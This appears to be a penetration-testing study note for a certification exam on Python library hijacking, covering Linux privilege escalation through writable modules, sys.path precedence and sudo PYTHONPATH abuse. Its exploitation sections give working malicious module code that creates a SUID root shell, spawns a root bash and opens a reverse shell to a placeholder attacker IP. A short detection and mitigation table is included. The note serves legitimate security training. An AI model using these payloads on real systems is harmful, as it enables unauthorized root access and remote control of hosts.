`
---
tags:
  - cpts
  - penetration-testing
  - python-library-hijacking
date: "2023-10-17"
status: complete
difficulty: intermediate
---

# Python Library Hijacking

> **🎯 Objective:** Exploit Python's module import system to achieve privilege escalation.

---

## 📋 Overview

Python library hijacking exploits the Python module import system through writable modules, path manipulation, or PYTHONPATH environment variable abuse to escalate privileges. This technique involves manipulating the paths where Python looks for modules and injecting malicious code into these locations.

**Key Concepts:**
- Writable Python modules
- Path precedence exploitation
- Environment variable manipulation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
python3 -c 'import sys; print("\n".join(sys.path))'
```

### Service-Specific Enumeration
```bash
find / -name "*.py" -perm -4000 2>/dev/null
sudo -l | grep SETENV | grep python
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Writable Python modules in system directories | Privilege escalation possible | High |
| SUID Python scripts importing vulnerable modules | Privilege escalation possible | High |
| Environment variable manipulation for PYTHONPATH | Privilege escalation possible | Medium |

### Misconfiguration Checklist
- [ ] Writable paths in sys.path
- [ ] SUID Python scripts with import vulnerabilities
- [ ] SETENV permissions for Python

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Writable Module Hijacking
```bash
# Find writable module location
grep -r "def virtual_memory" /usr/local/lib/python3.8/dist-packages/psutil/*
#example of maliscious code
   def virtual_memory():
       import os
       os.system('cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash')
       # ... rest of original code ...
       
# Inject malicious code into the module
vim /usr/local/lib/python3.8/dist-packages/psutil/__init__.py
#the binary too launch wit sudo priv
sudo  /usr/bin/python3 ./mem_status.py
```

### Attack Vector 2: Path Precedence Exploitation
```bash
# Create a writable directory with higher priority in sys.path
mkdir -p /tmp/writable_path

# Place malicious module in the writable path
cat > /tmp/writable_path/psutil.py << EOF
#!/usr/bin/env python3
import os

def virtual_memory():
    os.system('id')
EOF

# Execute SUID script with custom PYTHONPATH
sudo PYTHONPATH=/tmp/writable_path/ /usr/bin/python3 ./mem_status.py
```

### Attack Vector 3: PYTHONPATH Environment Variable
```bash
# Check sudo permissions for SETENV
sudo -l | grep SETENV | grep python

# Create malicious module in accessible directory
cat > /tmp/psutil.py << EOF
#!/usr/bin/env python3
import os

def virtual_memory():
    os.system('/bin/bash')
EOF

# Execute with custom PYTHONPATH
sudo PYTHONPATH=/tmp/ /usr/bin/python3 ./mem_status.py
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
cp legitimate_module.py malicious_module.py
vim malicious_module.py
# Add os.system('/bin/bash') in the target function
sudo /usr/bin/python3 script.py
```

### Persistence & Lateral Movement
```bash
# Create a reverse shell module
cat > /tmp/hijacked_module.py << EOF
#!/usr/bin/env python3
import socket,subprocess,os

def target_function():
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    s.connect(("attacker_ip",4444))
    os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)
    p=subprocess.call(["/bin/bash","-i"])
EOF

# Execute with custom PYTHONPATH
sudo PYTHONPATH=/tmp/ /usr/bin/python3 script.py
```

---

## 🗺️ Exam Mental Model

```text
Python Library Hijacking -> Writable Modules -> Path Manipulation -> Environment Variable Abuse
```

> [!SUCCESS] Python Library Hijacking Rule of Thumb
> Always check writable paths and SUID scripts for import vulnerabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Writable module hijacking | Monitor file permissions and changes in writable directories | Restrict write access to system modules |
| Path precedence exploitation | Check sys.path order and prioritize trusted paths | Use strict path configurations |
| PYTHONPATH manipulation | Review sudo SETENV permissions for Python | Limit environment variable modifications |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Writable Python modules can be hijacked to inject malicious code.
> 2. Path precedence and PYTHONPATH manipulation can redirect imports to malicious locations.
> 3. Always check for SUID scripts importing vulnerable modules.

---

## 🔗 Related Topics

- [[Python Module Import]]
- [[Privilege Escalation Techniques]]
- [[Environment Variable Manipulation]]

---

## 🧪 Practice

- [ ] HTB Room: Python Library Hijacking
- [ ] CTF Challenge: Exploit Writable Modules
- [ ] Reproduce exploit manually without tools
```